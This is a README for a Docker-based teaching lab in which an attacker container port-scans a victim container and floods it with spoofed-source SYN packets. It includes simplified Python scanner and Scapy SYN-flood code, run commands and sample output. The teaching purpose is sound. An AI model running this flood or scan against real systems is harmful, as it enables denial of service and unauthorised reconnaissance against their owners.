
<div align="center">

```
██████╗  ██████╗  ██████╗██╗  ██╗███████╗██████╗     ███╗   ██╗███████╗████████╗
██╔══██╗██╔═══██╗██╔════╝██║ ██╔╝██╔════╝██╔══██╗    ████╗  ██║██╔════╝╚══██╔══╝
██║  ██║██║   ██║██║     █████╔╝ █████╗  ██████╔╝    ██╔██╗ ██║█████╗     ██║   
██║  ██║██║   ██║██║     ██╔═██╗ ██╔══╝  ██╔══██╗    ██║╚██╗██║██╔══╝     ██║   
██████╔╝╚██████╔╝╚██████╗██║  ██╗███████╗██║  ██║    ██║ ╚████║███████╗   ██║   
╚═════╝  ╚═════╝  ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝    ╚═╝  ╚═══╝╚══════╝   ╚═╝   
```

# Experiment 16 — Docker Network Security Lab

### Port Scanning & SYN Flood DoS Attack Simulation

![Python](https://img.shields.io/badge/Python-3.x-3776AB?style=flat-square&logo=python&logoColor=white)
![Docker](https://img.shields.io/badge/Docker-Containerized-2496ED?style=flat-square&logo=docker&logoColor=white)
![Scapy](https://img.shields.io/badge/Scapy-Packet_Crafting-00B4D8?style=flat-square)
![License](https://img.shields.io/badge/Purpose-Educational_Only-orange?style=flat-square)

> **A fully isolated, Docker-based network security laboratory demonstrating TCP port scanning and SYN Flood Denial-of-Service attacks — all contained within a private virtual network with zero impact on external systems.**

</div>

---

## 📑 Table of Contents

1. [What This Experiment Is About](#-what-this-experiment-is-about)
2. [Core Concepts](#-core-concepts)
3. [Lab Architecture](#-lab-architecture)
4. [File Structure](#-file-structure)
5. [File-by-File Breakdown](#-file-by-file-breakdown)
6. [How the Port Scanner Works](#-how-the-port-scanner-works)
7. [How the DoS Attack Works](#-how-the-dos-attack-works)
8. [How the Simulation Works](#-how-the-simulation-works)
9. [How to Run — Real Docker Lab](#-how-to-run--real-docker-lab)
10. [How to Run — Browser Simulation](#-how-to-run--browser-simulation)
11. [Results & Observations](#-results--observations)
12. [Learning Outcomes](#-learning-outcomes)

---

## 🎯 What This Experiment Is About

This experiment builds a **complete, self-contained network security lab** inside Docker. Two Ubuntu containers — an **Attacker** and a **Victim** — are placed on a private bridge network and never touch the internet.

The experiment covers two fundamental attack concepts studied in network security:

| Experiment Phase | Technique | Tool Used |
|:-:|:-:|:-:|
| Phase 1 | **TCP Port Scanning** | `port_scan.py` + Python sockets |
| Phase 2 | **SYN Flood DoS Attack** | `DoS5.py` + Scapy |

Both phases are also fully simulated visually in a browser-based interactive demo (`index.html`) so you can understand exactly what happens at each step — with animated packets, live terminals, and real-time stats.

---

## 🧠 Core Concepts

### 1 · What is a Docker Bridge Network?

Docker can create private virtual LANs called **bridge networks**. Containers placed on the same bridge network can talk to each other with static IP addresses, but cannot reach the outside internet unless explicitly allowed. This makes them perfect for security experiments.

```
  Your PC (Host)
       │
  ─────┼──────────────────────────────────
       │     Docker Engine
       │
  ┌────┴──────────────────────────────┐
  │        lab_net  (10.0.0.0/24)     │  ← Private virtual LAN
  │                                   │
  │  attacker_node       victim_node  │
  │   10.0.0.3    ◄────►   10.0.0.8  │
  └───────────────────────────────────┘
         ▲                   ▲
    NET_RAW              nc -lvkp 8080
    NET_ADMIN            (listening)
```

### 2 · What is a TCP Port Scan?

A port scanner attempts to **connect to every port** in a range. If the connection succeeds → port is open. If it times out or is refused → port is closed. This is called a **TCP Connect Scan** (also known as a full-open scan).

```
  For each port P in [start..end]:
  
    Attacker                     Victim
       │                            │
       │──── TCP SYN ──────────────►│
       │                            │
       │◄─── TCP SYN-ACK ──────────│  ← Port OPEN  ✓
       │  OR                        │
       │◄─── TCP RST ──────────────│  ← Port CLOSED ✗
       │  OR                        │
       │     (timeout)              │  ← Port FILTERED ✗
```

### 3 · What is a SYN Flood DoS Attack?

A **SYN Flood** exploits the TCP three-way handshake. Normally:

```
  Client ──── SYN ────────────────► Server
  Client ◄─── SYN-ACK ────────────  Server   (server allocates resources)
  Client ──── ACK ────────────────► Server   (connection established)
```

In a SYN Flood, the attacker sends **thousands of SYN packets with a fake (spoofed) source IP**. The server responds with SYN-ACK packets to the fake IP — but those packets go nowhere. The server waits for an ACK that never comes, keeping each half-open connection alive in its **connection table** until timeout.

```
  Attacker (spoofed: 10.0.0.99)          Victim (10.0.0.8)
        │                                      │
        │──── SYN [sport=random] ─────────────►│  Server allocates slot
        │──── SYN [sport=random] ─────────────►│  Server allocates slot
        │──── SYN [sport=random] ─────────────►│  Server allocates slot
        │       × 50 packets                   │
        │                                      │
        │              ×  ACK never arrives    │
        │                                      │
        │                           [TABLE FULL — legitimate
        │                            connections REJECTED]
```

> **Why it works:** The server's `SYN backlog queue` (connection table) has a finite size. Once it fills up with half-open connections, no real user can connect — causing a **Denial of Service**.

---

## 🏗️ Lab Architecture

```
┌─────────────────────────────────────────────────────────────────┐
│                     HOST MACHINE (Windows)                      │
│                                                                 │
│  ┌─────────────────────────────────────────────────────────┐   │
│  │            Docker Bridge Network: lab_net               │   │
│  │                  Subnet: 10.0.0.0/24                    │   │
│  │                  Gateway: 10.0.0.1                      │   │
│  │                                                         │   │
│  │   ┌─────────────────┐         ┌─────────────────────┐  │   │
│  │   │  attacker_node  │         │     victim_node      │  │   │
│  │   │                 │         │                      │  │   │
│  │   │  IP: 10.0.0.3   │◄───────►│  IP: 10.0.0.8        │  │   │
│  │   │                 │         │                      │  │   │
│  │   │  Capabilities:  │         │  Services:           │  │   │
│  │   │  • NET_RAW      │         │  • nc -lvkp 8080     │  │   │
│  │   │  • NET_ADMIN    │         │    (TCP listener)    │  │   │
│  │   │                 │         │                      │  │   │
│  │   │  Programs:      │         │  Packages:           │  │   │
│  │   │  • port_scan.py │         │  • python3           │  │   │
│  │   │  • DoS5.py      │         │  • netcat-openbsd    │  │   │
│  │   │  • scapy        │         │  • net-tools         │  │   │
│  │   │  • tcpdump      │         │  • iputils-ping      │  │   │
│  │   └─────────────────┘         └─────────────────────┘  │   │
│  └─────────────────────────────────────────────────────────┘   │
└─────────────────────────────────────────────────────────────────┘
```

---

## 📁 File Structure

```
Experiment_16/
│
├── 📂  simulation/                 ← Interactive browser simulation folder
│   ├── 🌐  index.html             ← Interactive browser simulation (open this!)
│   ├── 🎨  style.css              ← Simulation UI styles (dark glassmorphism)
│   └── ⚙️   simulation.js          ← Simulation engine (port scan + DoS logic)
│
├── 🐍  port_scan.py               ← Real Python port scanner script
├── 🐍  DoS5.py                    ← Real Python SYN Flood DoS script (uses Scapy)
│
├── 📄  scan_results.txt           ← Actual output from running port_scan.py
├── 📄  attack_results.txt         ← Actual output from running DoS5.py
├── 📄  openports.txt              ← Port scanner output file (auto-generated)
│
├── 📚  Lecture16.pdf                   ← Supporting lecture notes
│
└── 📖  README.md                  ← This file
```

---

## 📋 File-by-File Breakdown

### `index.html` — Interactive Simulation
> **Open this in any browser. No server needed.**

The main simulation page. It is a single-page web application with 5 interactive tabs that let you **step through the entire experiment visually** without needing Docker. It contains:

- A live **network diagram** showing the attacker and victim containers connected over the Docker bridge
- Animated **packet dots** flying from attacker → victim during scans and attacks
- **Real-time stats** (packets sent, open ports found, phase, victim load)
- A mock **terminal emulator** that shows realistic output for every command

---

### `style.css` — Simulation Stylesheet

Defines the entire visual theme of the simulation:

- **Dark glassmorphism** design with translucent panels and blur effects
- **Cyan/purple gradient** palette inspired by cybersecurity tooling
- Animations: victim node **pulses red** during the DoS attack, packet dots glide across the lane, terminal cursor blinks, progress bars fill smoothly
- Fully responsive layout (works on tablet and mobile too)

---

### `simulation.js` — Simulation Engine

The JavaScript logic that powers the interactive demo. Key functions:

| Function | What It Does |
|----------|-------------|
| `runSetupCmd(btn)` | Animates Docker setup steps in the terminal one by one |
| `startPortScan()` | Simulates scanning ports 8000–8100, printing dots and detecting port 8080 |
| `startDoS()` | Fires 50 animated SYN packets, fills the victim's load meter to 100% |
| `startCapture()` | Generates a realistic tcpdump-style packet table with SYN rows |
| `animatePacket(type)` | Spawns colored packet dots that fly across the network diagram lane |
| `addTermLine()` | Appends a styled line to any terminal element |

State is tracked in a global `state` object so the stats strip always reflects the current phase accurately.

---

### `port_scan.py` — TCP Port Scanner

**Language:** Python 3 · **Library:** `socket` (standard library, no installs needed)

This script performs a **TCP Connect Scan** — the most basic and reliable form of port scanning.

```python
# Core logic (simplified)
for port in range(start_port, end_port + 1):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(0.1)                        # 100ms timeout
    result = sock.connect_ex((host, port))      # 0 = success (port open)
    if result == 0:
        open_ports.append(port)
```

After scanning, it cross-references `/etc/services` to display the standard **service name** for each open port, then saves all open ports to `openports.txt`.

**Usage:**
```bash
python3 port_scan.py <target_ip> <start_port> <end_port>

# Example (from inside attacker_node):
python3 port_scan.py 10.0.0.8 8000 8100
```

---

### `DoS5.py` — SYN Flood Attack Script

**Language:** Python 3 · **Library:** `Scapy` (must be installed via pip)

This script crafts raw TCP/IP packets from scratch using Scapy and sends them in a loop — simulating a SYN Flood attack.

```python
# Core logic (simplified)
for i in range(count):
    ip_header  = IP(src=srcIP, dst=destIP)         # Spoofed source IP
    tcp_header = TCP(flags="S",                     # SYN flag only
                     sport=RandShort(),             # Random source port
                     dport=destPort)
    packet = ip_header / tcp_header                 # Stack the layers
    send(packet, verbose=False)                     # Fire!
```

**Key points:**
- `flags="S"` means only the **SYN bit** is set — this is what makes it a half-open connection
- `sport=RandShort()` randomises the source port each time to avoid simple port-based filtering
- `src=srcIP` lets you spoof any source IP — the victim cannot trace replies back to the real attacker
- Requires `NET_RAW` capability (hence the `--cap-add=NET_RAW` flag when creating the Docker container)

**Usage:**
```bash
python3 DoS5.py <spoofed_src_ip> <dest_ip> <dest_port> <packet_count>

# Example:
python3 DoS5.py 10.0.0.99 10.0.0.8 8080 50
```

---

### `scan_results.txt` — Port Scanner Output

The actual terminal output captured when `port_scan.py` was run live inside the Docker lab:

```
Scanning 10.0.0.8 from port 8000 to 8100
................................................................................8080 ....................

Open ports:
8080 : http-alt 8080/tcp webcache # WWW caching service
Results saved to openports.txt
```

Each `.` represents a closed port. `8080` printed in the middle is the discovered open port.

---

### `attack_results.txt` — DoS Attack Output

The actual terminal output captured when `DoS5.py` was run live:

```
Sending 50 SYN packets from 10.0.0.99 to 10.0.0.8:8080
Sent 1 packets...
Sent 11 packets...
...
Done! Sent 50 packets.
```

---

### `openports.txt` — Scanner Output File

Auto-generated by `port_scan.py`. Contains just the port numbers found to be open, one per line. Used for scripting and piping into other tools.

```
8080
```

---

## 🔍 How the Port Scanner Works

```
┌─────────────────────────────────────────────────────┐
│                   port_scan.py                      │
│                                                     │
│  Read args: host, start_port, end_port              │
│        │                                            │
│        ▼                                            │
│  For each port in [start_port .. end_port]:         │
│    ┌─────────────────────────────────────────┐      │
│    │  Create TCP socket                      │      │
│    │  Set timeout = 100ms                    │      │
│    │  Try connect(host, port)                │      │
│    │       │                                 │      │
│    │    Success? ──YES──► Add to open_ports  │      │
│    │       │              Print port number  │      │
│    │      NO                                 │      │
│    │       │                                 │      │
│    │    Print "."  (closed/filtered)         │      │
│    │  Close socket                           │      │
│    └─────────────────────────────────────────┘      │
│        │                                            │
│        ▼                                            │
│  Look up each open port in /etc/services            │
│  Print service name + port info                     │
│  Save port numbers to openports.txt                 │
└─────────────────────────────────────────────────────┘
```

---

## 💥 How the DoS Attack Works

```
┌─────────────────────────────────────────────────────────────────┐
│                        DoS5.py Flow                             │
│                                                                 │
│  Read args: srcIP, destIP, destPort, count                      │
│        │                                                        │
│        ▼                                                        │
│  For i in range(count):                                         │
│    ┌────────────────────────────────────────────────────────┐   │
│    │                                                        │   │
│    │  Build IP Header:                                      │   │
│    │    src = 10.0.0.99  (SPOOFED — fake address)           │   │
│    │    dst = 10.0.0.8   (real victim)                      │   │
│    │                                                        │   │
│    │  Build TCP Header:                                     │   │
│    │    flags = "S"   ← only SYN bit set                   │   │
│    │    sport = RandShort()  ← random source port          │   │
│    │    dport = 8080   ← victim's open port                │   │
│    │                                                        │   │
│    │  Stack:  packet = IP / TCP                             │   │
│    │                                                        │   │
│    │  Send packet at Layer 3 using Scapy                    │   │
│    └────────────────────────────────────────────────────────┘   │
│        │                                                        │
│        ▼                                                        │
│  Victim receives SYN → allocates connection slot                │
│  Victim sends SYN-ACK → to 10.0.0.99 (doesn't exist)          │
│  Victim waits for ACK... times out... slot stays occupied       │
│  After 50 packets: connection table exhausted                   │
│  Legitimate connections are now REFUSED                         │
└─────────────────────────────────────────────────────────────────┘
```

### Why Scapy?

Normal Python sockets operate at Layer 4 (TCP/UDP). They let you send data, but they **cannot set individual TCP flags or spoof IP addresses** — the OS kernel fills those in automatically.

Scapy operates at **Layer 2/3 (raw packets)**. It gives you complete control over every byte of every header, which is what makes packet-crafting experiments like this possible.

---

## 🌐 How the Simulation Works

The browser simulation (`index.html`) mirrors the real Docker lab — but entirely in JavaScript.

```
User Opens index.html
        │
        ▼
┌───────────────────────────────────────────────────────┐
│                    5 Tabs                             │
│                                                       │
│  ⚙️ Setup                                             │
│    → Click ▶ Run on each step                         │
│    → Terminal animates with realistic Docker output   │
│    → Node indicators light up green as containers go │
│      online                                           │
│                                                       │
│  🔍 Port Scan                                         │
│    → Configure target IP and port range               │
│    → Click Start Scan                                 │
│    → simulation.js loops through ports                │
│    → Prints "." for each closed port                  │
│    → Prints port number (8080) when open              │
│    → Animated cyan packet dot flies across lane        │
│    → openports.txt panel appears with result          │
│                                                       │
│  💥 DoS Attack                                        │
│    → Configure spoofed IP, victim, port, count        │
│    → Click Launch SYN Flood                           │
│    → Terminal streams packet count updates            │
│    → Red SYN packet dots animate across lane          │
│    → Victim card turns red and pulses                 │
│    → Load meter fills from 0% → 100%                  │
│    → Packet structure panel shows IP + TCP layers     │
│                                                       │
│  📡 Packet Capture                                    │
│    → Simulates tcpdump output                         │
│    → Table fills with rows: timestamp, src, dst,      │
│      flags [S], sequence numbers                      │
│                                                       │
│  📋 Report                                            │
│    → Full observation table                           │
│    → Conclusion paragraph                             │
│    → 9 learning outcomes                              │
└───────────────────────────────────────────────────────┘
```

---

## 🐳 How to Run — Real Docker Lab

> Requires: [Docker Desktop](https://www.docker.com/products/docker-desktop/) installed and running on Windows.
> All commands below are written for **Windows PowerShell**. Open PowerShell and paste them directly.

### Step 1 — Create the Private Network

```powershell
docker network create --subnet=10.0.0.0/24 lab_net
```

### Step 2 — Launch the Victim Container

Open **PowerShell** and run (use the backtick `` ` `` for line-continuation):

```powershell
docker run -it `
  --name victim_node `
  --network lab_net `
  --ip 10.0.0.8 `
  ubuntu:latest bash
```

Inside the victim, install packages (these run inside the Linux container, so `&&` and `/` are fine):

```bash
apt update && apt install -y python3 netcat-openbsd net-tools iputils-ping iproute2
```

Start the TCP listener on port 8080:

```bash
nc -lvkp 8080
```

Expected output:
```
Listening on 0.0.0.0 8080
```

### Step 3 — Launch the Attacker Container

Open a **new PowerShell window** and run:

```powershell
docker run -it `
  --name attacker_node `
  --network lab_net `
  --ip 10.0.0.3 `
  --cap-add=NET_RAW `
  --cap-add=NET_ADMIN `
  ubuntu:latest bash
```

Inside the attacker, install packages (these run inside Linux, so standard bash syntax applies):

```bash
apt update && apt install -y python3 python3-pip python3-venv tcpdump net-tools iputils-ping iproute2
python3 -m venv venv && source venv/bin/activate
pip install scapy
```

### Step 4 — Verify Connectivity

```bash
ping 10.0.0.8 -c 4
```

Expected:
```
64 bytes from 10.0.0.8: icmp_seq=1 ttl=64 time=0.12 ms
4 packets transmitted, 4 received, 0% packet loss
```

### Step 5 — Copy Scripts into Attacker

From your **Windows host** (PowerShell):

```powershell
docker cp port_scan.py attacker_node:/root/
docker cp DoS5.py attacker_node:/root/
```

### Step 6 — Run the Port Scanner

Inside the attacker container:

```bash
cd /root
python3 port_scan.py 10.0.0.8 8000 8100
```

Expected output:
```
Scanning 10.0.0.8 from port 8000 to 8100
................................................................................8080 ....................

Open ports:
8080 : http-alt 8080/tcp webcache
Results saved to openports.txt
```

### Step 7 — Run the SYN Flood

Inside the attacker container (must be in virtual environment with Scapy):

```bash
python3 DoS5.py 10.0.0.99 10.0.0.8 8080 50
```

Expected output:
```
Sending 50 SYN packets from 10.0.0.99 to 10.0.0.8:8080
Sent 1 packets...
Sent 11 packets...
...
Done! Sent 50 packets.
```

### Step 8 — Capture Packets with tcpdump (Optional)

In a **third terminal**, while the attack runs:

```bash
docker exec -it victim_node bash
tcpdump -vvv -nn -i eth0 host 10.0.0.3 -s 1514 -S -X
```

You will see raw SYN packets arriving continuously with spoofed source IPs.

### Step 9 — Cleanup

Run in PowerShell on your Windows host:

```powershell
docker stop attacker_node victim_node
docker rm   attacker_node victim_node
docker network rm lab_net
```

---

## 🌐 How to Run — Browser Simulation

No Docker, no Python, no installation required.

```
1. Open Windows File Explorer
2. Navigate to:  Network_security\Experiment_16\simulation\
3. Double-click: index.html
4. It opens in your default browser
```

Then follow the tab flow:

```
⚙️ Setup  →  🔍 Port Scan  →  💥 DoS Attack  →  📡 Packet Capture  →  📋 Report
```

Each tab has **▶ buttons** you click to animate the simulation step by step.

---

## 📊 Results & Observations

| # | Action | Tool / Command | Observed Result |
|---|--------|---------------|-----------------|
| 1 | Create Docker network | `docker network create` | `lab_net` (10.0.0.0/24) created |
| 2 | Launch victim | `docker run` | `victim_node` online @ 10.0.0.8 |
| 3 | Launch attacker | `docker run --cap-add=NET_RAW` | `attacker_node` online @ 10.0.0.3 |
| 4 | Start TCP listener | `nc -lvkp 8080` | Listening on 0.0.0.0:8080 |
| 5 | Verify connectivity | `ping 10.0.0.8` | 4/4 packets, 0% loss |
| 6 | Port scan 8000–8100 | `port_scan.py` | ✅ **Port 8080 open** (http-alt) |
| 7 | SYN Flood attack | `DoS5.py` + Scapy | ✅ **50 SYN packets sent**, victim flooded |
| 8 | Packet capture | `tcpdump` | SYN packets visible, no ACK reply |

---

## 🎓 Learning Outcomes

After completing this experiment you will understand:

- ✅ **Docker bridge networking** — how containers get private IPs and communicate
- ✅ **Static IP assignment** — `--ip` flag with custom subnets
- ✅ **TCP three-way handshake** — SYN → SYN-ACK → ACK
- ✅ **TCP Connect Port Scanning** — socket-based reconnaissance
- ✅ **Raw packet crafting with Scapy** — building IP and TCP headers from scratch
- ✅ **SYN Flood mechanics** — half-open connections exhausting a server's backlog queue
- ✅ **IP address spoofing** — how attackers hide their real identity
- ✅ **Packet inspection with tcpdump** — reading live network traffic
- ✅ **Linux networking utilities** — `ip addr`, `ip route`, `hostname -I`, `netcat`
- ✅ **The `/etc/services` database** — mapping port numbers to service names

---

## ⚠️ Disclaimer

> This experiment is **strictly for educational purposes** within an isolated Docker environment.
> All traffic stays within the private `lab_net` bridge — no external network is ever touched.
> Never replicate these techniques on real networks, production systems, or without explicit written permission. Unauthorized port scanning and DoS attacks are **illegal**.

---

<div align="center">

**Experiment 16 · Docker Network Security Lab**

*Built with Python · Docker · Scapy · HTML/CSS/JS*

</div>
